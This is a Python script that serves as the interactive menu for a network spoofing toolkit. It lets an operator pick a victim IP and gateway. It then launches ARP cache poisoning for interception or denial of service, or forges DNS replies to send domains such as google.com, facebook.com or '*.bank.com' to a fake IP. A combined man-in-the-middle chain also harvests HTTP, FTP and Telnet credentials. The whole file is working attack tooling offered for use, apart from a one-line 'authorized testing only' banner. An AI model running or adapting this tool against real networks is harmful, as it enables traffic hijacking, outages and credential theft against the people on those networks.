#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════╗
║          SPOOFING TOOLKIT  —  INTERACTIVE MENU                      ║
║                                                                      ║
║  1. ARP Spoofing     — MitM · DoS · One-way · Network scan         ║
║  2. DNS Spoofing     — selective · spoof-all · rules file · NXDOM  ║
║  3. Combined MitM    — full ARP + DNS + credential capture chain    ║
║  P. PCAP Settings    — toggle capture, set output directory         ║
║  0. Exit                                                            ║
╚══════════════════════════════════════════════════════════════════════╝

Usage:
    sudo python3 spoof_menu.py      (root required for raw sockets)
"""

import sys
import os
import re
import time
import threading
from datetime import datetime

# ── Resolve module imports ────────────────────────────────────────────────────
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
PARENT_DIR  = os.path.dirname(SCRIPT_DIR)
sys.path.insert(0, SCRIPT_DIR)
sys.path.insert(0, PARENT_DIR)

# Create utils/ shim so attack scripts' 'from utils.spoof_utils import' works
# when everything is in the same folder (flat layout)
_utils_dir = os.path.join(SCRIPT_DIR, "utils")
if not os.path.isdir(_utils_dir):
    os.makedirs(_utils_dir, exist_ok=True)
    _init_py = os.path.join(_utils_dir, "__init__.py")
    _shim_py = os.path.join(_utils_dir, "spoof_utils.py")
    if not os.path.exists(_init_py):
        open(_init_py, "w").close()
    if not os.path.exists(_shim_py):
        _src = os.path.join(SCRIPT_DIR, "spoof_utils.py")
        if os.path.exists(_src):
            with open(_shim_py, "w") as _fh:
                _fh.writelines([
                    "# Auto-generated shim\n",
                    "import sys, os\n",
                    "sys.path.insert(0, " + repr(SCRIPT_DIR) + ")\n",
                    "from spoof_utils import *\n",
                ])

DEFAULT_RULES = os.path.join(SCRIPT_DIR, "spoof_rules.txt")

# ── Optional Scapy (needed for PCAP) ─────────────────────────────────────────
try:
    from scapy.all import wrpcap, sniff, conf as _scapy_conf
    _scapy_conf.verb = 0
    SCAPY = True
except ImportError:
    SCAPY = False


# ═════════════════════════════════════════════════════════════════════════════
# COLOURS & UI HELPERS
# ═════════════════════════════════════════════════════════════════════════════

class C:
    RED  = "\033[91m"; GRN  = "\033[92m"; YLW  = "\033[93m"
    CYN  = "\033[96m"; MAG  = "\033[95m"; BLU  = "\033[94m"
    BOLD = "\033[1m";  DIM  = "\033[2m";  R    = "\033[0m"
    LINE = "\033[90m" + "─" * 70 + "\033[0m"


def banner():
    os.system('clear' if os.name != 'nt' else 'cls')
    print(f"""{C.MAG}{C.BOLD}
  ███████╗██████╗  ██████╗  ██████╗ ███████╗
  ██╔════╝██╔══██╗██╔═══██╗██╔═══██╗██╔════╝
  ███████╗██████╔╝██║   ██║██║   ██║█████╗
  ╚════██║██╔═══╝ ██║   ██║██║   ██║██╔══╝
  ███████║██║     ╚██████╔╝╚██████╔╝██║
  ╚══════╝╚═╝      ╚═════╝  ╚═════╝ ╚═╝  Toolkit{C.R}
{C.YLW}  Network Spoofing Suite  ·  Interactive Menu{C.R}
{C.DIM}  Authorized security testing only  ·  sudo required{C.R}
{C.LINE}""")


def hdr(title, description=""):
    print(f"\n{C.LINE}")
    print(f"  {C.BOLD}{C.MAG}{title}{C.R}")
    if description:
        print(f"  {C.DIM}{description}{C.R}")
    print(f"{C.LINE}\n")


def info(m):  print(f"{C.CYN}  [*]{C.R} {m}")
def ok(m):    print(f"{C.GRN}  [+]{C.R} {m}")
def warn(m):  print(f"{C.YLW}  [!]{C.R} {m}")
def err(m):   print(f"{C.RED}  [✗]{C.R} {m}")
def sep():    print(f"  {C.DIM}{'─' * 50}{C.R}")


def ask(prompt, default=""):
    try:
        v = input(f"  {C.YLW}→{C.R} {prompt} [{C.BOLD}{default}{C.R}]: ").strip()
        return v if v else default
    except (KeyboardInterrupt, EOFError):
        print()
        return default


def ask_int(prompt, default, lo=1, hi=65535):
    while True:
        raw = ask(prompt, str(default))
        try:
            v = int(raw)
            if lo <= v <= hi:
                return v
            warn(f"Must be {lo}–{hi}")
        except ValueError:
            warn("Please enter a whole number")


def ask_float(prompt, default):
    while True:
        raw = ask(prompt, str(default))
        try:
            return float(raw)
        except ValueError:
            warn("Please enter a number")


def pause():
    input(f"\n  {C.DIM}Press Enter to return to menu…{C.R}")


# ═════════════════════════════════════════════════════════════════════════════
# PCAP CAPTURE ENGINE
# Passive background sniffer — captures ALL traffic during an attack.
# ═════════════════════════════════════════════════════════════════════════════

_pcap_enabled  = False
_pcap_dir      = "./pcaps"
_pcap_active   = False
_pcap_packets  = []
_pcap_lock     = threading.Lock()
_pcap_stop_evt = None
_pcap_thread   = None


class PCAPCapture:
    """
    Inline passive PCAP capture — no tshark needed.

    Filename format:
        <AttackName>_<YYYYMMDD>_<HHMMSS>.pcap
        e.g.  ARP_Spoof_MitM_20240427_143022.pcap
    """

    path   = None
    _label = ""

    @classmethod
    def start(cls, attack_name: str):
        global _pcap_active, _pcap_packets, _pcap_stop_evt, _pcap_thread

        if not _pcap_enabled:
            return
        if not SCAPY:
            warn("Scapy not installed — PCAP unavailable.  pip3 install scapy")
            return

        safe = re.sub(r"[^A-Za-z0-9_-]", "_", attack_name.strip())
        safe = re.sub(r"_+", "_", safe).strip("_")
        ts   = datetime.now().strftime("%Y%m%d_%H%M%S")

        os.makedirs(_pcap_dir, exist_ok=True)
        cls.path   = os.path.join(_pcap_dir, f"{safe}_{ts}.pcap")
        cls._label = attack_name

        with _pcap_lock:
            _pcap_packets = []
            _pcap_active  = True

        _pcap_stop_evt = threading.Event()

        def _sniffer():
            try:
                sniff(
                    prn         = _pcap_record,
                    store       = False,
                    stop_filter = lambda _: _pcap_stop_evt.is_set(),
                )
            except Exception:
                pass

        _pcap_thread = threading.Thread(target=_sniffer, daemon=True)
        _pcap_thread.start()
        info(f"PCAP capture started  →  {C.BOLD}{cls.path}{C.R}")

    @classmethod
    def stop(cls):
        global _pcap_active, _pcap_packets, _pcap_stop_evt, _pcap_thread

        if not _pcap_active:
            return

        if _pcap_stop_evt:
            _pcap_stop_evt.set()
        if _pcap_thread:
            _pcap_thread.join(timeout=3)

        with _pcap_lock:
            _pcap_active = False
            pkts = list(_pcap_packets)
            _pcap_packets = []

        if not pkts:
            if cls.path:
                warn(f"No packets captured for '{cls._label}'")
            return

        try:
            wrpcap(cls.path, pkts)
            size = os.path.getsize(cls.path)
            ok(f"PCAP saved  →  {C.BOLD}{cls.path}{C.R}  "
               f"({len(pkts):,} packets · {size:,} bytes)")
        except Exception as e:
            warn(f"wrpcap failed: {e}")


def _pcap_record(pkt):
    global _pcap_active, _pcap_packets
    if _pcap_active:
        with _pcap_lock:
            _pcap_packets.append(pkt)


def _pcap_status():
    if _pcap_enabled:
        return (f"  {C.GRN}{C.BOLD}PCAP  ON{C.R}  "
                f"{C.DIM}→ {_pcap_dir}  "
                f"(AttackName_YYYYMMDD_HHMMSS.pcap){C.R}")
    else:
        return (f"  {C.YLW}PCAP  OFF{C.R}  "
                f"{C.DIM}— press P to configure  "
                f"(each attack will prompt you){C.R}")


def _maybe_start_pcap(label: str) -> bool:
    """
    Start capture if PCAP is globally ON.
    If OFF, offer a one-off capture for this run.
    Returns True if a session was started.
    """
    global _pcap_enabled

    if _pcap_enabled:
        PCAPCapture.start(label)
        return True

    sep()
    ans = ask("Save this attack to a PCAP file? (y/n)", "n").lower()
    if ans == "y":
        _pcap_enabled = True
        PCAPCapture.start(label)
        return True
    return False


def _stop_pcap(was_temp: bool):
    global _pcap_enabled
    PCAPCapture.stop()
    if was_temp:
        _pcap_enabled = False


# ═════════════════════════════════════════════════════════════════════════════
# PCAP SETTINGS SUBMENU
# ═════════════════════════════════════════════════════════════════════════════

def menu_pcap_settings():
    global _pcap_enabled, _pcap_dir

    while True:
        banner()
        hdr("PCAP Settings", "Configure inline packet capture for attack sessions")
        print(_pcap_status())
        print()
        print(f"  {C.CYN}1.{C.R}  Toggle PCAP  "
              f"({'currently ' + C.GRN + 'ON' + C.R if _pcap_enabled else 'currently ' + C.YLW + 'OFF' + C.R})")
        print(f"  {C.CYN}2.{C.R}  Set output directory   "
              f"{C.DIM}(current: {_pcap_dir}){C.R}")
        print(f"  {C.CYN}0.{C.R}  Back to main menu")
        print()

        choice = ask("Select", "0")

        if choice == "1":
            _pcap_enabled = not _pcap_enabled
            state = f"{C.GRN}ENABLED{C.R}" if _pcap_enabled else f"{C.YLW}DISABLED{C.R}"
            print(f"\n  PCAP capture {state}")
            if _pcap_enabled:
                info(f"Output dir : {C.BOLD}{_pcap_dir}{C.R}")
                info("Format     : AttackName_YYYYMMDD_HHMMSS.pcap")
            time.sleep(1)

        elif choice == "2":
            new_dir = ask("Output directory", _pcap_dir).strip()
            if new_dir:
                _pcap_dir = new_dir
                try:
                    os.makedirs(_pcap_dir, exist_ok=True)
                    ok(f"PCAP directory set  →  {C.BOLD}{_pcap_dir}{C.R}")
                except Exception as e:
                    warn(f"Could not create directory: {e}")
            time.sleep(1)

        elif choice == "0":
            break
        else:
            warn("Enter 1, 2 or 0")


# ═════════════════════════════════════════════════════════════════════════════
# HELPERS — interface & gateway selection shown in every tool sub-menu
# ═════════════════════════════════════════════════════════════════════════════

def _pick_interface():
    """Show available interfaces and let user pick one."""
    try:
        from spoof_utils import get_interfaces, get_default_interface
        ifaces  = get_interfaces()
        default = get_default_interface() or "eth0"

        if ifaces:
            print(f"\n  {C.DIM}Available interfaces:{C.R}")
            for name, info_dict in ifaces.items():
                ip  = info_dict.get("ip", "?")
                mac = info_dict.get("mac", "?")
                print(f"    {C.CYN}•{C.R} {name:<12} {ip:<18} {mac}")
        else:
            default = "eth0"
    except Exception:
        default = "eth0"

    return ask("Network interface", default)


def _detect_gateway():
    """Try to auto-detect gateway IP."""
    try:
        from spoof_utils import get_gateway_ip
        gw = get_gateway_ip()
        return gw or ""
    except Exception:
        return ""


def _wireless_report():
    """Show wireless adapter status."""
    try:
        from spoof_utils import WirelessChecker
        wc = WirelessChecker()
        wc.detect()
        wc.report()
    except Exception:
        pass


# ═════════════════════════════════════════════════════════════════════════════
# TOOL 1 — ARP SPOOFING
# ═════════════════════════════════════════════════════════════════════════════

def menu_arp_spoof():
    while True:
        banner()
        hdr("ARP Spoofing",
            "ARP cache poisoning — MitM · DoS · One-way · Network scan")
        print(_pcap_status())
        print()
        print(f"  {C.BOLD}Attack Modes:{C.R}")
        print(f"  {C.CYN}1.{C.R}  MitM           — poison both victim + gateway, intercept all traffic")
        print(f"  {C.CYN}2.{C.R}  DoS            — poison victim with fake MAC, kill connectivity")
        print(f"  {C.CYN}3.{C.R}  One-way        — poison victim only, capture outbound traffic")
        print()
        print(f"  {C.BOLD}Discovery:{C.R}")
        print(f"  {C.CYN}4.{C.R}  Network scan   — ARP scan to discover live hosts first")
        print(f"  {C.CYN}5.{C.R}  Interactive    — guided setup: scan → select victim → attack")
        print()
        print(f"  {C.DIM}  MitM requires root + enables IP forwarding")
        print(f"  {C.DIM}  Credential capture: HTTP POST, FTP USER/PASS, Telnet{C.R}")
        print()
        print(f"  {C.CYN}0.{C.R}  Back")
        print()
        choice = ask("Select mode", "0")

        if choice == "0":
            break

        elif choice in ("1", "2", "3"):
            mode_map = {"1": "mitm", "2": "dos", "3": "oneway"}
            mode     = mode_map[choice]

            _wireless_report()
            iface    = _pick_interface()
            victim   = ask("Victim IP", "192.168.1.100")
            gw_auto  = _detect_gateway()
            gateway  = ask("Gateway IP", gw_auto or "192.168.1.1")
            capture  = ask("Enable credential capture? (y/n)", "y").lower() == "y"
            verbose  = ask("Verbose output? (y/n)", "y").lower() == "y"
            duration = ask("Duration in seconds (Enter = run until Ctrl+C)", "")
            duration = int(duration) if duration.isdigit() else None

            was_temp = _maybe_start_pcap(f"ARP_Spoof_{mode.upper()}")
            try:
                from arp_spoof import ARPSpoofer
                spoofer = ARPSpoofer(
                    iface      = iface,
                    victim_ip  = victim,
                    gateway_ip = gateway,
                    mode       = mode,
                    capture    = capture,
                    verbose    = verbose,
                )
                spoofer.start(duration=duration)

            except ImportError as ex:
                err(f"Could not import arp_spoof: {ex}")
            except SystemExit:
                pass   # ARPSpoofer calls sys.exit on MAC resolution failure
            except KeyboardInterrupt:
                warn("Interrupted.")
            finally:
                _stop_pcap(was_temp)
            pause()

        elif choice == "4":
            # Network scan only
            _wireless_report()
            iface = _pick_interface()
            try:
                from spoof_utils import get_network_cidr
                from arp_spoof import scan_network
                cidr = ask("Network CIDR", get_network_cidr(iface) or "192.168.1.0/24")
                was_temp = _maybe_start_pcap("ARP_Network_Scan")
                try:
                    hosts = scan_network(cidr, iface)
                    print(f"\n  Found {len(hosts)} live host(s)")
                except KeyboardInterrupt:
                    warn("Interrupted.")
                finally:
                    _stop_pcap(was_temp)
            except ImportError as ex:
                err(f"Import error: {ex}")
            pause()

        elif choice == "5":
            # Interactive guided setup
            _wireless_report()
            iface = _pick_interface()
            try:
                from arp_spoof import interactive_setup, ARPSpoofer
                victim, gateway, mode = interactive_setup(iface)
                capture  = ask("Enable credential capture? (y/n)", "y").lower() == "y"
                duration = ask("Duration in seconds (Enter = run until Ctrl+C)", "")
                duration = int(duration) if duration.isdigit() else None

                was_temp = _maybe_start_pcap(f"ARP_Spoof_{mode.upper()}")
                try:
                    spoofer = ARPSpoofer(
                        iface=iface, victim_ip=victim, gateway_ip=gateway,
                        mode=mode, capture=capture
                    )
                    spoofer.start(duration=duration)
                except (SystemExit, KeyboardInterrupt):
                    warn("Interrupted or setup failed.")
                finally:
                    _stop_pcap(was_temp)
            except ImportError as ex:
                err(f"Import error: {ex}")
            pause()

        else:
            warn("Enter 1–5 or 0")


# ═════════════════════════════════════════════════════════════════════════════
# TOOL 2 — DNS SPOOFING
# ═════════════════════════════════════════════════════════════════════════════

def menu_dns_spoof():
    while True:
        banner()
        hdr("DNS Spoofing",
            "Intercept & forge DNS responses — selective · spoof-all · rules · NXDOMAIN")
        print(_pcap_status())
        print()
        print(f"  {C.BOLD}Attack Modes:{C.R}")
        print(f"  {C.CYN}1.{C.R}  Selective spoof    — only redirect specific domains")
        print(f"  {C.CYN}2.{C.R}  Spoof all domains  — redirect every DNS query")
        print(f"  {C.CYN}3.{C.R}  Rules file         — load domain→IP mappings from file")
        print(f"  {C.CYN}4.{C.R}  Interactive rules  — add/remove rules from the menu")
        print()
        print(f"  {C.BOLD}Options available in all modes:{C.R}")
        print(f"  {C.DIM}  · With ARP poisoning — full MitM (victim + gateway needed)")
        print(f"  {C.DIM}  · Standalone — sniff DNS on the interface without ARP")
        print(f"  {C.DIM}  · Custom fake IP per domain")
        print(f"  {C.DIM}  · Wildcard patterns: *.bank.com{C.R}")
        print()
        print(f"  {C.CYN}0.{C.R}  Back")
        print()
        choice = ask("Select mode", "0")

        if choice == "0":
            break

        elif choice in ("1", "2", "3", "4"):
            _wireless_report()
            iface   = _pick_interface()
            fake_ip = ask("Fake IP to redirect domains to", "10.0.0.100")

            # ARP poisoning option
            do_arp  = ask("Enable ARP poisoning alongside DNS? (y/n)", "y").lower() == "y"
            victim  = None
            gateway = None
            if do_arp:
                victim  = ask("Victim IP",  "192.168.1.100")
                gw_auto = _detect_gateway()
                gateway = ask("Gateway IP", gw_auto or "192.168.1.1")

            verbose  = ask("Verbose output? (y/n)", "y").lower() == "y"
            duration = ask("Duration in seconds (Enter = run until Ctrl+C)", "")
            duration = int(duration) if duration.isdigit() else None

            # Build spoof_map
            spoof_map  = {}
            spoof_all  = False
            rules_file = None

            if choice == "1":    # Selective
                raw = ask("Domains to spoof (comma-sep, e.g. google.com,fb.com)",
                          "google.com,facebook.com")
                for d in raw.split(","):
                    d = d.strip()
                    if d:
                        custom_ip = ask(f"  Fake IP for {d} (Enter = {fake_ip})", fake_ip)
                        spoof_map[d] = custom_ip or fake_ip

            elif choice == "2":  # Spoof all
                spoof_all = True
                info(f"All DNS queries will be redirected to {fake_ip}")

            elif choice == "3":  # Rules file
                rules_file = ask("Rules file path", DEFAULT_RULES)
                if not os.path.exists(rules_file):
                    warn(f"File not found: {rules_file}")
                    warn("Will use default spoof rules instead")
                    rules_file = None

            elif choice == "4":  # Interactive rules
                print(f"\n  {C.DIM}Add spoof rules one by one. Enter blank domain to start.{C.R}")
                while True:
                    d = ask("Domain (blank to finish)", "").strip()
                    if not d:
                        break
                    ip = ask(f"Fake IP for {d}", fake_ip)
                    spoof_map[d] = ip or fake_ip

            was_temp = _maybe_start_pcap("DNS_Spoof")
            try:
                from dns_spoof import DNSSpoofer

                spoofer = DNSSpoofer(
                    iface      = iface,
                    spoof_map  = spoof_map if spoof_map else None,
                    spoof_all  = spoof_all,
                    fake_ip    = fake_ip,
                    victim_ip  = victim,
                    gateway_ip = gateway,
                    do_arp     = do_arp,
                    verbose    = verbose,
                )

                # Load rules file after construction (adds to existing map)
                if rules_file:
                    spoofer.load_rules_file(rules_file)

                spoofer.start(duration=duration)

            except ImportError as ex:
                err(f"Could not import dns_spoof: {ex}")
            except SystemExit:
                pass
            except KeyboardInterrupt:
                warn("Interrupted.")
            finally:
                _stop_pcap(was_temp)
            pause()

        else:
            warn("Enter 1–4 or 0")


# ═════════════════════════════════════════════════════════════════════════════
# TOOL 3 — COMBINED MITM
# ═════════════════════════════════════════════════════════════════════════════

def menu_combined_mitm():
    while True:
        banner()
        hdr("Combined MitM Attack",
            "Full chain: ARP poison + DNS spoof + HTTP/FTP credential capture")
        print(_pcap_status())
        print()
        print(f"  {C.BOLD}Attack phases (run simultaneously):{C.R}")
        print(f"  {C.DIM}  Phase 1 — ARP Thread   : poison victim ↔ gateway every 2s{C.R}")
        print(f"  {C.DIM}  Phase 2 — Sniffer Thread: intercept all victim traffic{C.R}")
        print(f"  {C.DIM}              DNS queries  → inject forged responses{C.R}")
        print(f"  {C.DIM}              HTTP POST    → extract username/password{C.R}")
        print(f"  {C.DIM}              FTP sessions → extract USER/PASS{C.R}")
        print(f"  {C.DIM}  Phase 3 — Cleanup       : restore ARP tables on Ctrl+C{C.R}")
        print()
        print(f"  {C.CYN}1.{C.R}  Full MitM       — default domains, auto fake IP")
        print(f"  {C.CYN}2.{C.R}  Custom domains  — specify exact domains to hijack")
        print(f"  {C.CYN}3.{C.R}  Timed attack    — run for N seconds then auto-stop")
        print(f"  {C.CYN}4.{C.R}  Custom fake IP  — specify where to redirect victims")
        print()
        print(f"  {C.DIM}  All modes require: interface · victim IP · gateway IP{C.R}")
        print()
        print(f"  {C.CYN}0.{C.R}  Back")
        print()
        choice = ask("Select mode", "0")

        if choice == "0":
            break

        elif choice in ("1", "2", "3", "4"):
            _wireless_report()
            iface   = _pick_interface()
            victim  = ask("Victim IP",  "192.168.1.100")
            gw_auto = _detect_gateway()
            gateway = ask("Gateway IP", gw_auto or "192.168.1.1")

            # Fake IP
            try:
                from spoof_utils import get_interface_ip
                iface_ip = get_interface_ip(iface) or "10.0.0.100"
            except Exception:
                iface_ip = "10.0.0.100"

            fake_ip = iface_ip

            if choice in ("3", "4"):
                fake_ip = ask("Fake IP to redirect DNS to", iface_ip)

            # Domain list
            domains = {}

            if choice == "2":
                raw = ask("Domains to hijack (comma-sep)", "google.com,facebook.com")
                for d in raw.split(","):
                    d = d.strip()
                    if d:
                        domains[d] = fake_ip

            # Duration
            duration = None
            if choice == "3":
                duration = ask_int("Duration (seconds)", 60, 1, 86400)

            verbose = ask("Verbose output? (y/n)", "y").lower() == "y"

            was_temp = _maybe_start_pcap("Combined_MitM")
            try:
                from combined_mitm import CombinedMitM

                attack = CombinedMitM(
                    iface         = iface,
                    victim_ip     = victim,
                    gateway_ip    = gateway,
                    spoof_domains = domains if domains else None,
                    fake_ip       = fake_ip,
                )
                attack.start(duration=duration)

            except ImportError as ex:
                err(f"Could not import combined_mitm: {ex}")
            except SystemExit:
                pass
            except KeyboardInterrupt:
                warn("Interrupted.")
            finally:
                _stop_pcap(was_temp)
            pause()

        else:
            warn("Enter 1–4 or 0")


# ═════════════════════════════════════════════════════════════════════════════
# MAIN MENU
# ═════════════════════════════════════════════════════════════════════════════

def main_menu():
    while True:
        banner()

        # Root and Scapy status
        is_root   = (os.name == "posix" and os.geteuid() == 0)
        root_str  = (f"{C.GRN}root ✓{C.R}" if is_root
                     else f"{C.RED}not root ✗  (sudo required){C.R}")
        scapy_str = (f"{C.GRN}Scapy ✓{C.R}" if SCAPY
                     else f"{C.YLW}Scapy ✗  (pip3 install scapy){C.R}")

        print(f"  {root_str}   {scapy_str}")
        print(_pcap_status())
        print()

        print(f"  {C.BOLD}SPOOFING TOOLS{C.R}\n")

        print(f"  {C.CYN}1.{C.R}  ARP Spoofing     "
              f"{C.DIM}MitM · DoS · One-way · network scan{C.R}")
        print(f"  {C.CYN}2.{C.R}  DNS Spoofing     "
              f"{C.DIM}selective · spoof-all · rules file · wildcards{C.R}")
        print(f"  {C.CYN}3.{C.R}  Combined MitM    "
              f"{C.DIM}ARP + DNS + HTTP/FTP credential capture chain{C.R}")
        print()
        print(f"  {C.CYN}P.{C.R}  PCAP Settings    "
              f"{'  ' + C.GRN + '● capture ON' + C.R if _pcap_enabled else '  ' + C.DIM + '○ capture OFF' + C.R}")
        print()
        print(f"  {C.CYN}0.{C.R}  Exit")
        print()

        if not is_root:
            warn("Run with sudo — raw sockets require root")
            print()

        choice = ask("Enter selection", "0").strip().lower()

        if   choice == "0": print(f"\n  {C.DIM}Exiting.{C.R}\n"); sys.exit(0)
        elif choice == "1": menu_arp_spoof()
        elif choice == "2": menu_dns_spoof()
        elif choice == "3": menu_combined_mitm()
        elif choice == "p": menu_pcap_settings()
        else:
            warn("Enter 1–3, P, or 0")
            time.sleep(0.8)


# ═════════════════════════════════════════════════════════════════════════════
# ENTRY POINT
# ═════════════════════════════════════════════════════════════════════════════

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print(f"\n\n  {C.DIM}Interrupted.{C.R}\n")
        sys.exit(0)